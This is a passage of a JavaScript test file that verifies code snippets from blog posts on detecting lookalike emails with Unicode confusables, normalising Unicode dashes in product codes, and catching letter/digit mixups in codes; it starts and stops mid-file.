  assert.notStrictEqual(skeleton("Mia@example.com", prototypes), got.emailKey("rnia@example.com"));
  assert.strictEqual(got.emailKey("Mia@example.com"), got.emailKey("rnia@example.com"));
});
ok("le: 20,000 rows take under a second", () => {
  const column = Array.from({ length: 20000 }, (_, i) => `user${i}@example.com`);
  column.push("user1@ex\u0430mple.com");
  const start = Date.now();
  const problems = find(column, ["user1@example.com"]);
  assert(Date.now() - start < 1000);
  assert.deepStrictEqual(problems.map((p) => p.index), [20000]);
});
ok("le: the load snippet works and refuses a bad response", async () => {
  const run = (fetch) => new (Object.getPrototypeOf(async () => {}).constructor)(
    "fetch", "parseConfusables", "// Browser: serve your copy of the file with your app and parse it once.\nconst response = await fetch(\"/data/confusables.txt\");\nif (!response.ok) throw new Error(`confusables.txt: HTTP ${response.status}`);\nconst prototypes = parseConfusables(await response.text());\n" + "\nreturn prototypes;")(fetch, parseConfusables);
  const reply = (status, body) => async () => ({ ok: status === 200, status, text: async () => body });
  assert.strictEqual((await run(reply(200, leText))).size, 6712);
  await assert.rejects(run(reply(404, "Not found")), /HTTP 404/);
  await assert.rejects(run(reply(200, "<!doctype html><html></html>")), /line 1: not/);
});
ok("le: snippets have no invisible or Cyrillic characters", () => {
  for (const s of ["const stored = [\"bo@example.com\", \"bob@example.com\"];\nconst imported = [\"bo@ex\\u0430mple.com\", \"b0b@example.com\"];\n\nimported.filter((email) => stored.includes(email)); // [] - no duplicates found\n", "// Reads Unicode's confusables.txt into a Map from a character to its\n// prototype: the character or short sequence that stands for its lookalikes.\nfunction parseConfusables(text) {\n  const prototypes = new Map();\n  const toChars = (hex) =>\n    String.fromCodePoint(...hex.split(\" \").map((code) => parseInt(code, 16)));\n  text.split(/\\r?\\n/).forEach((line, i) => {\n    const data = line.split(\"#\")[0].trim();\n    if (data === \"\") return; // a comment or a blank line\n    const fields = data.split(\";\").map((field) => field.trim());\n    const valid = fields.length === 3 &&\n      /^[0-9A-F]{4,6}$/.test(fields[0]) &&\n      /^[0-9A-F]{4,6}( [0-9A-F]{4,6})*$/.test(fields[1]);\n    if (!valid) throw new Error(`confusables.txt line ${i + 1}: not an entry`);\n    prototypes.set(toChars(fields[0]), toChars(fields[1]));\n  });\n  if (prototypes.size === 0) throw new Error(\"confusables.txt: no entries\");\n  return prototypes;\n}\n", "// Browser: serve your copy of the file with your app and parse it once.\nconst response = await fetch(\"/data/confusables.txt\");\nif (!response.ok) throw new Error(`confusables.txt: HTTP ${response.status}`);\nconst prototypes = parseConfusables(await response.text());\n", "// Zero-width space, soft hyphen and other characters that show nothing.\nconst IGNORABLE = /\\p{Default_Ignorable_Code_Point}/u;\n\n// The UTS #39 skeleton of left-to-right text. Two values look alike when\n// their skeletons are equal. Compare skeletons; never show or store them\n// in place of the value.\nfunction skeleton(text, prototypes) {\n  let result = \"\";\n  for (const char of text.normalize(\"NFD\")) {\n    if (IGNORABLE.test(char)) continue;\n    result += prototypes.get(char) ?? char;\n  }\n  return result.normalize(\"NFD\");\n}\n", "// One cleaning rule for every email you compare: imported, stored or keyed.\n// NFC makes \"e\" + a separate accent mark equal to the single character.\n// Lowercasing the whole address is a product choice (see below).\n// Accepts null and numbers, because cells can be empty or numeric.\nfunction cleanEmail(value) {\n  if (value == null) return \"\";\n  return String(value).normalize(\"NFC\").trim().toLowerCase();\n}\n\n// The key two emails must share to look alike. The skeleton is lowercased\n// too, because confusables.txt maps the digit 0 to a capital O.\nfunction emailKey(value, prototypes) {\n  return skeleton(cleanEmail(value), prototypes).toLowerCase();\n}\n", "// Finds imported emails that look like a stored email or another row,\n// but are not equal to it. Exact duplicates are left to your normal check.\nfunction findLookalikeEmails(column, prototypes, stored = []) {\n  const storedSet = new Set(stored.map(cleanEmail).filter(Boolean));\n  const emails = column.map(cleanEmail);\n  const keys = emails.map((email) => emailKey(email, prototypes));\n\n  // Group every different spelling by its skeleton.\n  const groups = new Map(); // skeleton -> Set of spellings\n  const add = (key, email) => {\n    if (!groups.has(key)) groups.set(key, new Set());\n    groups.get(key).add(email);\n  };\n  for (const email of storedSet) add(emailKey(email, prototypes), email);\n  emails.forEach((email, i) => add(keys[i], email));\n\n  const problems = [];\n  emails.forEach((email, index) => {\n    if (email === \"\" || storedSet.has(email)) return; // empty, or stored exactly\n    const key = keys[index];\n    // An empty key means only invisible characters: the cell looks empty but is not.\n    const looksLike = key === \"\" ? [] : [...groups.get(key)].filter((other) => other !== email);\n    if (key !== \"\" && looksLike.length === 0) return;\n    const knownMatches = looksLike.filter((other) => storedSet.has(other));\n    problems.push({ index, email, looksLike, knownMatches, oddChars: oddChars(email, looksLike) });\n  });\n  return problems;\n}\n\n// Characters outside printable ASCII that the email has more of than every\n// spelling it looks like: usually the ones the user has to retype.\nfunction oddChars(email, looksLike) {\n  const count = (text, char) => text.split(char).length - 1;\n  const unusual = [...new Set(email.match(/[^\\x20-\\x7e]/gu) ?? [])];\n  return unusual.filter((char) =>\n    looksLike.every((other) => count(other, char) < count(email, char)));\n}\n", "// Shows a character as its code point, so the user can see what to retype.\nconst codePoint = (char) =>\n  \"U+\" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, \"0\");\n\nconst stored = [\"bo@example.com\", \"Bob@example.com\", \"m\\u00fcller@example.de\"];\nconst column = [\"bo@ex\\u0430mple.com\", \"B0B@example.com\", \"rn\\u00fcller@example.de\", \"kim@example.com\"];\n\nfor (const problem of findLookalikeEmails(column, prototypes, stored)) {\n  const row = problem.index + 2; // header in row 1, no rows skipped\n  const odd = problem.oddChars.map(codePoint).join(\" \") || \"none\";\n  console.log(`Row ${row}: looks like ${problem.looksLike.join(\", \")}; odd: ${odd}`);\n}\n// Row 2: looks like bo@example.com; odd: U+0430\n// Row 3: looks like bob@example.com; odd: none\n// Row 4: looks like m\u00fcller@example.de; odd: none\n", "// Save emailKey(email, prototypes) in an indexed column next to each\n// stored email, computed by the same code as the import.\n\n// On import: the keys of the column, without repeats or empty cells.\nconst importKeys = [...new Set(column.map((email) => emailKey(email, prototypes)))]\n  .filter((key) => key !== \"\");\n\n// Ask your database for the stored emails whose key is in importKeys\n// (for example WHERE email_key = ANY($1)), then pass them as stored:\n// findLookalikeEmails(column, prototypes, storedMatches);\n"]) {
    assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
    assert(!/[\u0370-\u04ff]/.test(s));
  }
});
}

// --- blog/normalize-unicode-dashes-hyphen-javascript ---
{
// Characters that mean the hyphen wherever they appear in a code.
const ALWAYS_HYPHEN = new Set([
  "\u2010", // hyphen
  "\u2011", // non-breaking hyphen
  "\u2012", // figure dash
  "\u2013", // en dash
  "\u2014", // em dash
  "\u2015", // horizontal bar
  "\u2212", // minus sign
  "\u207b", // superscript minus
  "\u208b", // subscript minus
  "\ufe31", // vertical em dash (NFKC gives the em dash)
  "\ufe32", // vertical en dash (NFKC gives the en dash)
  "\ufe58", // small em dash
  "\ufe63", // small hyphen-minus
  "\uff0d", // full-width hyphen-minus
]);

// Letters that look like a dash. They mean the hyphen only between two
// ASCII letters or digits; elsewhere they are part of a Japanese word.
const HYPHEN_BETWEEN_ASCII = new Set([
  "\u30fc", // long vowel mark (katakana-hiragana prolonged sound mark)
  "\uff70", // its half-width form
]);

const isAsciiAlnum = (char) => /^[A-Za-z0-9]$/.test(char ?? "");
const codePoint = (char) =>
  "U+" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, "0");

// Returns the code with lookalike dashes replaced by "-", the code points
// it replaced, and dash-like characters it left alone for a person to check.
function normalizeDashes(code) {
  const chars = [...String(code ?? "")]; // split by code point, not UTF-16 unit
  const replaced = new Set();
  const unsure = new Set();
  const result = chars.map((char, i) => {
    if (ALWAYS_HYPHEN.has(char)) {
      replaced.add(codePoint(char));
      return "-";
    }
    if (HYPHEN_BETWEEN_ASCII.has(char)) {
      const before = isAsciiAlnum(chars[i - 1]);
      const after = isAsciiAlnum(chars[i + 1]);
      if (before && after) {
        replaced.add(codePoint(char));
        return "-";
      }
      if (before || after) unsure.add(codePoint(char)); // "SKU\u30fc" or "\u30fcSKU"
      return char;
    }
    if (char !== "-" && /\p{Dash}/u.test(char)) unsure.add(codePoint(char));
    return char;
  });
  return { code: result.join(""), replaced: [...replaced], unsure: [...unsure] };
}

const ndUse = (fn) => new Function("normalizeDashes", "codePoint", "// Your code format, checked after the dashes are fixed.\nconst CODE_PATTERN = /^[A-Za-z0-9]+(-[A-Za-z0-9]+)*$/;\n\nfunction checkCodeCell(value) {\n  const typed = String(value ?? \"\").trim();\n  // NFKC first: it turns full-width letters and digits into ASCII,\n  // so a long vowel mark between them has ASCII neighbours.\n  const { code, unsure } = normalizeDashes(typed.normalize(\"NFKC\"));\n  if (unsure.length > 0) return { error: `unclear dash ${unsure.join(\" \")}` };\n  if (!CODE_PATTERN.test(code)) return { error: \"not a valid code\" };\n  // Compare with what the user typed, so the note also covers NFKC changes.\n  const gone = [...new Set(typed)].filter((char) => !code.includes(char));\n  return { code, note: gone.length > 0 ? `replaced ${gone.map(codePoint).join(\" \")}` : \"\" };\n}\n\nconst column = [\n  \"AB\\u2013200\",\n  \"\\uff33\\uff2b\\uff35\\u30fc\\uff11\\uff10\", // full-width letters and digits\n  \"AB\\u301c12\",   // wave dash\n  \"AB\\uff5e12\",   // full-width tilde\n  \"SKU\\u30fc\",    // long vowel mark at the end\n];\nfor (const value of column) console.log(JSON.stringify(checkCodeCell(value)));\n// {\"code\":\"AB-200\",\"note\":\"replaced U+2013\"}\n// {\"code\":\"SKU-10\",\"note\":\"replaced U+FF33 U+FF2B U+FF35 U+30FC U+FF11 U+FF10\"}\n// {\"error\":\"unclear dash U+301C\"}\n// {\"error\":\"not a valid code\"}\n// {\"error\":\"unclear dash U+30FC\"}\n".replace(/\nconst column[\s\S]*$/, "\nreturn checkCodeCell;"))(fn, codePoint);
const checkCodeCell = ndUse(normalizeDashes);
const hex = (s) => [...s].map((c) => "U+" + c.codePointAt(0).toString(16).toUpperCase().padStart(4, "0")).join(" ");

ok("nd: the problem lines give what the comment says", () => {
  const src = "const stored = [\"AB-200\", \"SKU-10\"];\nconst imported = [\n  \"AB\\u2013200\",  // en dash\n  \"AB\\u2212200\",  // minus sign\n  \"SKU\\u30fc10\",  // Japanese long vowel mark\n];\n\nimported.filter((code) => stored.includes(code)); // [] - none match\n";
  assert.deepStrictEqual(new Function(src.replace(/\nimported\.filter/, "\nreturn imported.filter"))(), []);
  for (const code of ["AB–200", "AB−200", "SKUー10"]) assert.strictEqual(normalizeDashes(code).code === "AB-200" || normalizeDashes(code).code === "SKU-10", true);
});
ok("nd: the naive \\p{Dash} replace does what the post says", () => {
  const naive = new Function("// Tempting, but wrong for codes: misses the long vowel mark,\n// and turns a wave dash into a hyphen without asking.\nconst naive = (code) => code.replace(/\\p{Dash}/gu, \"-\");\n\nnaive(\"SKU\\u30fc10\"); // \"SKU\\u30fc10\" - unchanged\nnaive(\"AB\\u301c12\");  // \"AB-12\"\n".split("\n\nnaive(")[0] + "\nreturn naive;")();
  assert.strictEqual(naive("SKUー10"), "SKUー10");
  assert.strictEqual(naive("AB〜12"), "AB-12");
  assert("// Tempting, but wrong for codes: misses the long vowel mark,\n// and turns a wave dash into a hyphen without asking.\nconst naive = (code) => code.replace(/\\p{Dash}/gu, \"-\");\n\nnaive(\"SKU\\u30fc10\"); // \"SKU\\u30fc10\" - unchanged\nnaive(\"AB\\u301c12\");  // \"AB-12\"\n".includes('naive("SKU\\u30fc10"); // "SKU\\u30fc10" - unchanged'));
  assert("// Tempting, but wrong for codes: misses the long vowel mark,\n// and turns a wave dash into a hyphen without asking.\nconst naive = (code) => code.replace(/\\p{Dash}/gu, \"-\");\n\nnaive(\"SKU\\u30fc10\"); // \"SKU\\u30fc10\" - unchanged\nnaive(\"AB\\u301c12\");  // \"AB-12\"\n".includes('naive("AB\\u301c12");  // "AB-12"'));
});
ok("nd: every table row matches the code", () => {
  for (const [ch, [, , dash, nfkc, nd]] of [["\u2010", ["\u2010", "U+2010 hyphen", "yes", "unchanged", "-"]], ["\u2011", ["\u2011", "U+2011 non-breaking hyphen", "yes", "U+2010", "-"]], ["\u2013", ["\u2013", "U+2013 en dash", "yes", "unchanged", "-"]], ["\u2014", ["\u2014", "U+2014 em dash", "yes", "unchanged", "-"]], ["\u2212", ["\u2212", "U+2212 minus sign", "yes", "unchanged", "-"]], ["\uff0d", ["\uff0d", "U+FF0D full-width hyphen-minus", "yes", "U+002D (-)", "-"]], ["\u30fc", ["\u30fc", "U+30FC long vowel mark", "no", "unchanged", "- between ASCII letters or digits"]], ["\uff70", ["\uff70", "U+FF70 half-width long vowel mark", "no", "U+30FC", "- between ASCII letters or digits"]], ["\u4e00", ["\u4e00", "U+4E00 kanji \"one\"", "no", "unchanged", "unchanged"]], ["\u301c", ["\u301c", "U+301C wave dash", "yes", "unchanged", "flagged"]], ["\u2e3a", ["\u2e3a", "U+2E3A two-em dash", "yes", "unchanged", "flagged"]], ["\uff5e", ["\uff5e", "U+FF5E full-width tilde", "no", "U+007E (~)", "unchanged"]], ["\u2500", ["\u2500", "U+2500 box drawings light horizontal", "no", "unchanged", "unchanged"]]]) {
    assert.strictEqual(/\p{Dash}/u.test(ch) ? "yes" : "no", dash, hex(ch));
    const n = ch.normalize("NFKC");
    assert.strictEqual(n === ch ? "unchanged" : n < "\x7f" ? hex(n) + " (" + n + ")" : hex(n), nfkc, hex(ch));
    const mid = normalizeDashes("AB" + ch + "12");
    const end = normalizeDashes("AB" + ch);
    let got;
    if (mid.code === "AB-12" && end.code === "AB-") got = "-";
    else if (mid.code === "AB-12" && end.code === "AB" + ch && end.unsure.length === 1 && normalizeDashes("コ" + ch + "ヒ").code === "コ" + ch + "ヒ" && normalizeDashes("コ" + ch + "ヒ").unsure.length === 0) got = "- between ASCII letters or digits";
    else if (mid.code === "AB" + ch + "12" && mid.unsure.length === 1 && mid.replaced.length === 0) got = "flagged";
    else if (mid.code === "AB" + ch + "12" && mid.unsure.length === 0 && mid.replaced.length === 0) got = "unchanged";
    assert.strictEqual(got, nd, hex(ch));
  }
});
ok("nd: the three groups and the Unicode facts the post states", () => {
  assert.strictEqual(process.versions.unicode, "17.0");
  for (const ch of HYPHEN_BETWEEN_ASCII) assert(/\p{L}/u.test(ch) && !/\p{Dash}/u.test(ch), hex(ch));
  assert(/\p{scx=Hira}/u.test("ー") && /\p{scx=Kana}/u.test("ー") && /\p{scx=Kana}/u.test("ｰ"));
  assert(/\p{L}/u.test("一") && !/\p{Dash}/u.test("一") && !/\p{Dash}/u.test("～") && "～".normalize("NFKC") === "~" && !/\p{Dash}/u.test("\u00ad"));
  assert.deepStrictEqual(normalizeDashes("AB一12"), { code: "AB一12", replaced: [], unsure: [] });
  for (const ch of ALWAYS_HYPHEN) assert(/\p{Dash}/u.test(ch), hex(ch));
  assert.strictEqual("ｰ".normalize("NFKC"), "ー");
  assert.strictEqual("‑".normalize("NFKC"), "‐");
  // Every \p{Dash} character in Node 22 is either replaced or flagged.
  for (let c = 0; c <= 0x10ffff; c++) {
    if (c >= 0xd800 && c <= 0xdfff) continue;
    const ch = String.fromCodePoint(c);
    if (!/\p{Dash}/u.test(ch) || ch === "-") continue;
    const r = normalizeDashes("A" + ch + "1");
    assert(r.replaced.length + r.unsure.length === 1, hex(ch));
    // Same decision before and after NFKC, so step 1 alone and step 2 agree.
    const k = normalizeDashes("A" + ch.normalize("NFKC") + "1");
    assert.strictEqual(r.replaced.length, k.replaced.length + (ch.normalize("NFKC") === "-" ? 1 : 0), hex(ch));
  }
});
ok("nd: edge cases", () => {
  assert.deepStrictEqual(normalizeDashes("コーヒー-01"), { code: "コーヒー-01", replaced: [], unsure: [] });
  assert.deepStrictEqual(normalizeDashes("第一"), { code: "第一", replaced: [], unsure: [] });
  assert.deepStrictEqual(normalizeDashes("SKUー"), { code: "SKUー", replaced: [], unsure: ["U+30FC"] });
  assert.deepStrictEqual(normalizeDashes("ーSKU"), { code: "ーSKU", replaced: [], unsure: ["U+30FC"] });
  assert.deepStrictEqual(normalizeDashes("SKUーー10").unsure, ["U+30FC"]);
  assert.deepStrictEqual(normalizeDashes("ＳＫＵー１０"), { code: "ＳＫＵー１０", replaced: [], unsure: [] });
  assert.deepStrictEqual(normalizeDashes("ＳＫＵー１０".normalize("NFKC")).code, "SKU-10");
  assert.deepStrictEqual(normalizeDashes("A–B–C−D"), { code: "A-B-C-D", replaced: ["U+2013", "U+2212"], unsure: [] });
  assert.deepStrictEqual(normalizeDashes(null), { code: "", replaced: [], unsure: [] });
  assert.deepStrictEqual(normalizeDashes(undefined).code, "");
  assert.deepStrictEqual(normalizeDashes(123).code, "123");
  assert.deepStrictEqual(normalizeDashes("-5").code, "-5");
  // An emoji (two UTF-16 units) next to the mark is one neighbour, not ASCII.
  assert.deepStrictEqual(normalizeDashes("Aー😀").unsure, ["U+30FC"]);
  assert.strictEqual(normalizeDashes("😀–😀").code, "😀-😀");
  // Only dashes change.
  assert.strictEqual(normalizeDashes("Ａb C​").code, "Ａb C​");
});
ok("nd: checkCodeCell example prints what the comments say", () => {
  const src = "// Your code format, checked after the dashes are fixed.\nconst CODE_PATTERN = /^[A-Za-z0-9]+(-[A-Za-z0-9]+)*$/;\n\nfunction checkCodeCell(value) {\n  const typed = String(value ?? \"\").trim();\n  // NFKC first: it turns full-width letters and digits into ASCII,\n  // so a long vowel mark between them has ASCII neighbours.\n  const { code, unsure } = normalizeDashes(typed.normalize(\"NFKC\"));\n  if (unsure.length > 0) return { error: `unclear dash ${unsure.join(\" \")}` };\n  if (!CODE_PATTERN.test(code)) return { error: \"not a valid code\" };\n  // Compare with what the user typed, so the note also covers NFKC changes.\n  const gone = [...new Set(typed)].filter((char) => !code.includes(char));\n  return { code, note: gone.length > 0 ? `replaced ${gone.map(codePoint).join(\" \")}` : \"\" };\n}\n\nconst column = [\n  \"AB\\u2013200\",\n  \"\\uff33\\uff2b\\uff35\\u30fc\\uff11\\uff10\", // full-width letters and digits\n  \"AB\\u301c12\",   // wave dash\n  \"AB\\uff5e12\",   // full-width tilde\n  \"SKU\\u30fc\",    // long vowel mark at the end\n];\nfor (const value of column) console.log(JSON.stringify(checkCodeCell(value)));\n// {\"code\":\"AB-200\",\"note\":\"replaced U+2013\"}\n// {\"code\":\"SKU-10\",\"note\":\"replaced U+FF33 U+FF2B U+FF35 U+30FC U+FF11 U+FF10\"}\n// {\"error\":\"unclear dash U+301C\"}\n// {\"error\":\"not a valid code\"}\n// {\"error\":\"unclear dash U+30FC\"}\n";
  const lines = [];
  new Function("normalizeDashes", "codePoint", "console", src)(normalizeDashes, codePoint, { log: (s) => lines.push(s) });
  const want = src.split("\n").filter((l) => l.startsWith("// {")).map((l) => l.slice(3));
  assert.strictEqual(want.length, 5);
  assert.deepStrictEqual(lines, want);
});
ok("nd: checkCodeCell rejects what it must", () => {
  assert.deepStrictEqual(checkCodeCell("AB--200"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("-AB"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("AB––200"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell(""), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell(null), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("AB 200"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell(" AB200 "), { code: "AB200", note: "" });
  assert.deepStrictEqual(checkCodeCell("AB⸺1"), { error: "unclear dash U+2E3A" });
  assert.deepStrictEqual(checkCodeCell("ＡＢ－２"), { code: "AB-2", note: "replaced U+FF21 U+FF22 U+FF0D U+FF12" });
  assert.deepStrictEqual(checkCodeCell("ABｰ12"), { code: "AB-12", note: "replaced U+FF70" });
  assert.deepStrictEqual(checkCodeCell("ab\u2011c"), { code: "ab-c", note: "replaced U+2011" });
  assert.deepStrictEqual(checkCodeCell("AB-\u2460"), { code: "AB-1", note: "replaced U+2460" });
  assert.deepStrictEqual(checkCodeCell("AB\u00ad12"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("AB一12"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("AB\u250012"), { error: "not a valid code" });
  assert.strictEqual(checkCodeCell("A\u2013B-C").note, "replaced U+2013");
});
ok("nd: same results in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP nd chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage();
    const inputs = ["AB–200", "SKUー10", "コーヒー-01", "AB〜12", "SKUー", "Aー😀", "AB⸺1", "ABｰ12", null, 123];
    const got = await page.evaluate(([src, inputs]) => new Function(src + "\nreturn normalizeDashes;")()  && inputs.map((v) => new Function(src + "\nreturn normalizeDashes;")()(v)), ["// Characters that mean the hyphen wherever they appear in a code.\nconst ALWAYS_HYPHEN = new Set([\n  \"\\u2010\", // hyphen\n  \"\\u2011\", // non-breaking hyphen\n  \"\\u2012\", // figure dash\n  \"\\u2013\", // en dash\n  \"\\u2014\", // em dash\n  \"\\u2015\", // horizontal bar\n  \"\\u2212\", // minus sign\n  \"\\u207b\", // superscript minus\n  \"\\u208b\", // subscript minus\n  \"\\ufe31\", // vertical em dash (NFKC gives the em dash)\n  \"\\ufe32\", // vertical en dash (NFKC gives the en dash)\n  \"\\ufe58\", // small em dash\n  \"\\ufe63\", // small hyphen-minus\n  \"\\uff0d\", // full-width hyphen-minus\n]);\n\n// Letters that look like a dash. They mean the hyphen only between two\n// ASCII letters or digits; elsewhere they are part of a Japanese word.\nconst HYPHEN_BETWEEN_ASCII = new Set([\n  \"\\u30fc\", // long vowel mark (katakana-hiragana prolonged sound mark)\n  \"\\uff70\", // its half-width form\n]);\n\nconst isAsciiAlnum = (char) => /^[A-Za-z0-9]$/.test(char ?? \"\");\nconst codePoint = (char) =>\n  \"U+\" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, \"0\");\n\n// Returns the code with lookalike dashes replaced by \"-\", the code points\n// it replaced, and dash-like characters it left alone for a person to check.\nfunction normalizeDashes(code) {\n  const chars = [...String(code ?? \"\")]; // split by code point, not UTF-16 unit\n  const replaced = new Set();\n  const unsure = new Set();\n  const result = chars.map((char, i) => {\n    if (ALWAYS_HYPHEN.has(char)) {\n      replaced.add(codePoint(char));\n      return \"-\";\n    }\n    if (HYPHEN_BETWEEN_ASCII.has(char)) {\n      const before = isAsciiAlnum(chars[i - 1]);\n      const after = isAsciiAlnum(chars[i + 1]);\n      if (before && after) {\n        replaced.add(codePoint(char));\n        return \"-\";\n      }\n      if (before || after) unsure.add(codePoint(char)); // \"SKU\\u30fc\" or \"\\u30fcSKU\"\n      return char;\n    }\n    if (char !== \"-\" && /\\p{Dash}/u.test(char)) unsure.add(codePoint(char));\n    return char;\n  });\n  return { code: result.join(\"\"), replaced: [...replaced], unsure: [...unsure] };\n}\n", inputs]);
    assert.deepStrictEqual(got, inputs.map(normalizeDashes));
  } finally { await browser.close(); }
});
ok("nd: snippets have no invisible or non-ASCII characters", () => {
  for (const s of ["const stored = [\"AB-200\", \"SKU-10\"];\nconst imported = [\n  \"AB\\u2013200\",  // en dash\n  \"AB\\u2212200\",  // minus sign\n  \"SKU\\u30fc10\",  // Japanese long vowel mark\n];\n\nimported.filter((code) => stored.includes(code)); // [] - none match\n", "// Tempting, but wrong for codes: misses the long vowel mark,\n// and turns a wave dash into a hyphen without asking.\nconst naive = (code) => code.replace(/\\p{Dash}/gu, \"-\");\n\nnaive(\"SKU\\u30fc10\"); // \"SKU\\u30fc10\" - unchanged\nnaive(\"AB\\u301c12\");  // \"AB-12\"\n", "// Characters that mean the hyphen wherever they appear in a code.\nconst ALWAYS_HYPHEN = new Set([\n  \"\\u2010\", // hyphen\n  \"\\u2011\", // non-breaking hyphen\n  \"\\u2012\", // figure dash\n  \"\\u2013\", // en dash\n  \"\\u2014\", // em dash\n  \"\\u2015\", // horizontal bar\n  \"\\u2212\", // minus sign\n  \"\\u207b\", // superscript minus\n  \"\\u208b\", // subscript minus\n  \"\\ufe31\", // vertical em dash (NFKC gives the em dash)\n  \"\\ufe32\", // vertical en dash (NFKC gives the en dash)\n  \"\\ufe58\", // small em dash\n  \"\\ufe63\", // small hyphen-minus\n  \"\\uff0d\", // full-width hyphen-minus\n]);\n\n// Letters that look like a dash. They mean the hyphen only between two\n// ASCII letters or digits; elsewhere they are part of a Japanese word.\nconst HYPHEN_BETWEEN_ASCII = new Set([\n  \"\\u30fc\", // long vowel mark (katakana-hiragana prolonged sound mark)\n  \"\\uff70\", // its half-width form\n]);\n\nconst isAsciiAlnum = (char) => /^[A-Za-z0-9]$/.test(char ?? \"\");\nconst codePoint = (char) =>\n  \"U+\" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, \"0\");\n\n// Returns the code with lookalike dashes replaced by \"-\", the code points\n// it replaced, and dash-like characters it left alone for a person to check.\nfunction normalizeDashes(code) {\n  const chars = [...String(code ?? \"\")]; // split by code point, not UTF-16 unit\n  const replaced = new Set();\n  const unsure = new Set();\n  const result = chars.map((char, i) => {\n    if (ALWAYS_HYPHEN.has(char)) {\n      replaced.add(codePoint(char));\n      return \"-\";\n    }\n    if (HYPHEN_BETWEEN_ASCII.has(char)) {\n      const before = isAsciiAlnum(chars[i - 1]);\n      const after = isAsciiAlnum(chars[i + 1]);\n      if (before && after) {\n        replaced.add(codePoint(char));\n        return \"-\";\n      }\n      if (before || after) unsure.add(codePoint(char)); // \"SKU\\u30fc\" or \"\\u30fcSKU\"\n      return char;\n    }\n    if (char !== \"-\" && /\\p{Dash}/u.test(char)) unsure.add(codePoint(char));\n    return char;\n  });\n  return { code: result.join(\"\"), replaced: [...replaced], unsure: [...unsure] };\n}\n", "// Your code format, checked after the dashes are fixed.\nconst CODE_PATTERN = /^[A-Za-z0-9]+(-[A-Za-z0-9]+)*$/;\n\nfunction checkCodeCell(value) {\n  const typed = String(value ?? \"\").trim();\n  // NFKC first: it turns full-width letters and digits into ASCII,\n  // so a long vowel mark between them has ASCII neighbours.\n  const { code, unsure } = normalizeDashes(typed.normalize(\"NFKC\"));\n  if (unsure.length > 0) return { error: `unclear dash ${unsure.join(\" \")}` };\n  if (!CODE_PATTERN.test(code)) return { error: \"not a valid code\" };\n  // Compare with what the user typed, so the note also covers NFKC changes.\n  const gone = [...new Set(typed)].filter((char) => !code.includes(char));\n  return { code, note: gone.length > 0 ? `replaced ${gone.map(codePoint).join(\" \")}` : \"\" };\n}\n\nconst column = [\n  \"AB\\u2013200\",\n  \"\\uff33\\uff2b\\uff35\\u30fc\\uff11\\uff10\", // full-width letters and digits\n  \"AB\\u301c12\",   // wave dash\n  \"AB\\uff5e12\",   // full-width tilde\n  \"SKU\\u30fc\",    // long vowel mark at the end\n];\nfor (const value of column) console.log(JSON.stringify(checkCodeCell(value)));\n// {\"code\":\"AB-200\",\"note\":\"replaced U+2013\"}\n// {\"code\":\"SKU-10\",\"note\":\"replaced U+FF33 U+FF2B U+FF35 U+30FC U+FF11 U+FF10\"}\n// {\"error\":\"unclear dash U+301C\"}\n// {\"error\":\"not a valid code\"}\n// {\"error\":\"unclear dash U+30FC\"}\n"]) assert(/^[\x0a\x20-\x7e]*$/.test(s));
});
}

// --- blog/catch-letter-digit-mixups-product-codes-javascript ---
{
// Letters people type for a digit. Codes are compared in uppercase,
// so a lowercase l (which looks like 1) arrives here as "L".
const LOOKALIKES = { O: "0", I: "1", L: "1" };

// Opt-in: S, B and Z are common letters in codes, so these pairs give more
// false alarms. Add them when you see these mixups in your own files.
const MORE_LOOKALIKES = { S: "5", B: "8", Z: "2" };

// Codes that differ only by lookalike characters get the same key.
// Use it to compare codes, never to save or show them.
function lookalikeKey(code, map = LOOKALIKES) {
  return [...code.toUpperCase()].map((char) => map[char] ?? char).join("");
}

// Your code format: ASCII letters and digits in groups joined by single hyphens.
const CODE_PATTERN = /^[A-Za-z0-9]+(-[A-Za-z0-9]+)*$/;

// codes: the cells of the imported code column, in file order.
// stored: the codes already in your database.
// Returns one result per cell, in the same order, with a status:
//   "match"     - the code is stored (ignoring case)
//   "lookalike" - not stored, but looks like a stored code or another cell's code
//   "new"       - not stored and looks like nothing else
//   "error"     - empty, or not in your code format
function checkProductCodes(codes, stored, map = LOOKALIKES) {
  const storedCodes = new Set();
  const storedByKey = new Map(); // key -> stored codes with that key
  for (const value of stored) {
    const code = String(value).trim().toUpperCase();
    if (storedCodes.has(code)) continue;
    storedCodes.add(code);
    const key = lookalikeKey(code, map);
    if (!storedByKey.has(key)) storedByKey.set(key, []);
    storedByKey.get(key).push(code);
  }

  const cells = codes.map((value) => {
    const typed = String(value ?? "").trim();
    if (typed === "") return { status: "error", message: "empty" };
    // Test the format before uppercasing: toUpperCase turns some
    // non-ASCII letters, such as the dotless "\u0131", into ASCII ones.
    if (!CODE_PATTERN.test(typed)) return { status: "error", message: "not a valid code" };
    return { code: typed.toUpperCase() };
  });

  // Cells whose code is not stored, grouped by key, to compare them with each other.
  const newByKey = new Map(); // key -> indexes into codes
  cells.forEach((cell, index) => {
    if (cell.status || storedCodes.has(cell.code)) return;
    const key = lookalikeKey(cell.code, map);
    if (!newByKey.has(key)) newByKey.set(key, []);
    newByKey.get(key).push(index);
  });

  return cells.map((cell) => {
    if (cell.status) return cell;
    const { code } = cell;
    if (storedCodes.has(code)) return { code, status: "match" };
    const key = lookalikeKey(code, map);
    const similarStored = storedByKey.get(key) ?? [];
    // Other cells spelled differently; exact repeats of this code are not listed.
    const similarCells = newByKey.get(key).filter((other) => cells[other].code !== code);
    if (similarStored.length === 0 && similarCells.length === 0) return { code, status: "new" };
    return { code, status: "lookalike", similarStored, similarCells };
